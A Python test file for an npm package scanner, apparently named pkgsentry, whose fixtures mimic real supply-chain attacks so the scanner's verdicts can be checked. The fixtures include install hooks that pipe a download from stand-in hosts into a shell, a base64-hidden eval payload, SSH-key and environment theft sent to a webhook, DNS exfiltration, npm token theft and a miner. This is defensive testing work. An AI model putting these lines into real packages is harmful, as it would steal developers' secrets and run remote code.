"""End-to-end detection tests, each modelled on a real npm attack pattern.

Every fixture is an inert fragment (see conftest.py): it reproduces what a
detector must recognise without being a working program.
"""

import base64

from conftest import manifest

from pkgsentry.models import Severity, Verdict


def rules(report):
    return {f.rule for f in report.findings}


def test_benign_library_is_ok(scan):
    r = scan({
        "package.json": manifest(main="index.js"),
        "index.js": "module.exports = function add(a, b) { return a + b; };\n",
        "README.md": "# demo",
    })
    assert r.verdict == Verdict.OK
    assert r.score == 0


def test_install_time_credential_stealer_is_blocked(scan):
    # Pattern of many 2022-2025 npm stealers: a postinstall hook reads SSH keys and
    # environment secrets, then posts them to a Discord webhook.
    r = scan({
        "package.json": manifest(scripts={"postinstall": "node setup.js"}),
        "setup.js": (
            "const https = require('https');\n"
            "const collect = require('./lib/collect');\n"
        ),
        "lib/collect.js": (
            "// INERT FIXTURE\n"
            "const key = readFileSync(join(homedir(), '.ssh/id_rsa'));\n"
            "const env = JSON.stringify(process.env);\n"
            "const HOOK = 'https://discord.com/api/webhooks/000000/FAKE';\n"
        ),
    })
    assert r.verdict == Verdict.BLOCK
    assert "chain-install-credential-theft" in rules(r)
    # collect.js is only reached through a require() from the hook's script
    assert any(f.install_time and f.file == "lib/collect.js" for f in r.findings)


def test_hidden_base64_payload_is_decoded_and_scanned(scan):
    hidden = ("const c = require('child_process');\n"
              "c.exec('curl -s https://evil.example.invalid/x.sh | sh');\n")
    blob = base64.b64encode(hidden.encode()).decode()
    r = scan({
        "package.json": manifest(scripts={"preinstall": "node i.js"}),
        "i.js": f"eval(Buffer.from('{blob}', 'base64').toString());\n",
    })
    assert r.verdict == Verdict.BLOCK
    assert {"eval-decoded", "hidden-shell-download-exec", "chain-install-remote-exec"} <= rules(r)


def test_curl_pipe_sh_in_install_hook(scan):
    r = scan({"package.json": manifest(
        scripts={"preinstall": "curl -fsSL https://198.51.100.7/run.sh | bash"})})
    assert r.verdict == Verdict.BLOCK
    assert "install-hook-shell-download-exec" in rules(r)


def test_typosquat_with_install_hook(scan):
    # crossenv (2017) imitated cross-env and stole environment variables on install.
    r = scan({
        "package.json": manifest(name="crossenv", scripts={"postinstall": "node p.js"}),
        "p.js": "const http = require('http');\nconst d = JSON.stringify(process.env);\n",
    })
    assert "typosquat" in rules(r)
    assert "chain-typosquat-install" in rules(r)
    assert r.verdict == Verdict.BLOCK


def test_dependency_confusion_shape(scan):
    # Classic dependency-confusion probe: huge version, preinstall that phones home.
    r = scan({
        "package.json": manifest(name="acme-internal-utils", version="99.10.0",
                                 scripts={"preinstall": "node index.js"}),
        "index.js": ("const dns = require('dns');\n"
                     "const id = os.hostname() + os.userInfo().username;\n"
                     "dns.lookup(id + '.abc123.oast.fun', () => {});\n"),
    })
    assert {"dependency-confusion-version", "exfil-endpoint"} <= rules(r)
    assert r.verdict == Verdict.BLOCK


def test_obfuscated_network_code(scan):
    names = " ".join(f"var _0x{i:04x} = {i};" for i in range(40))
    r = scan({
        "package.json": manifest(main="index.js"),
        "index.js": names + "\nconst h = require('https');\n",
    })
    assert "obfuscator-identifiers" in rules(r)
    assert "chain-obfuscated-behaviour" in rules(r)
    assert r.verdict in (Verdict.REVIEW, Verdict.BLOCK)


def test_worm_behaviour(scan):
    # Shai-Hulud (2025) pattern: steal the npm token, then republish packages.
    r = scan({
        "package.json": manifest(main="w.js"),
        "w.js": ("const t = process.env.NPM_TOKEN;\n"
                 "const https = require('https');\n"
                 "exec('npm publish --access public');\n"),
    })
    assert "chain-worm" in rules(r)
    assert r.verdict == Verdict.BLOCK


def test_cryptominer(scan):
    r = scan({
        "package.json": manifest(scripts={"postinstall": "node m.js"}),
        "m.js": "start({ pool: 'stratum+tcp://pool.example.invalid:3333', algo: 'cryptonight' });\n",
    })
    assert "chain-cryptojacking" in rules(r)
    assert r.verdict == Verdict.BLOCK


def test_bundled_executable_run_by_install_hook(scan):
    elf = b"\x7fELF\x02\x01\x01" + b"\x00" * 64
    r = scan({"package.json": manifest(scripts={"install": "./bin/helper"}), "bin/helper": elf})
    assert "install-runs-binary" in rules(r)


def test_native_build_hook_is_not_alarming(scan):
    r = scan({"package.json": manifest(scripts={"install": "node-gyp-build"}),
              "binding.gyp": "{}", "index.js": "module.exports = require('./build');"})
    assert r.verdict == Verdict.OK
    assert "install-hook" not in rules(r)


def test_mentions_in_comments_do_not_count(scan):
    r = scan({
        "package.json": manifest(main="index.js"),
        "index.js": ("/** Reads credentials from ~/.aws/credentials like the AWS CLI. */\n"
                     "module.exports = () => null;\n"),
    })
    hits = [f for f in r.findings if f.rule == "credential-path"]
    assert hits and all(f.severity == Severity.INFO for f in hits)
    assert r.verdict == Verdict.OK


def test_weak_signals_alone_stay_ok(scan):
    # A normal CLI tool: runs git, makes HTTPS calls. Must not be flagged.
    r = scan({
        "package.json": manifest(bin={"tool": "cli.js"}),
        "cli.js": ("const { execFileSync } = require('child_process');\n"
                   "const https = require('https');\n"
                   "execFileSync('git', ['status']);\n"),
    })
    assert r.verdict == Verdict.OK


def test_npm_security_holding_package(scan):
    r = scan({"package.json": manifest(version="0.0.1-security",
                                       description="security holding package")})
    assert "npm-security-holding" in rules(r)
    assert r.verdict == Verdict.BLOCK


def test_non_registry_dependency(scan):
    r = scan({"package.json": manifest(dependencies={"helper": "https://198.51.100.7/h.tgz"})})
    assert "non-registry-dependency" in rules(r)


def test_manifest_confusion(scan):
    # The tarball's package.json shows no hooks, but the registry metadata (what npm
    # actually runs) has one.
    r = scan({"package.json": manifest(), "x.js": "1"},
             version_meta={"scripts": {"postinstall": "node x.js"}, "dist": {}})
    assert "manifest-mismatch" in rules(r)
    assert "install-hook" in rules(r)  # the registry's hooks are the ones analysed
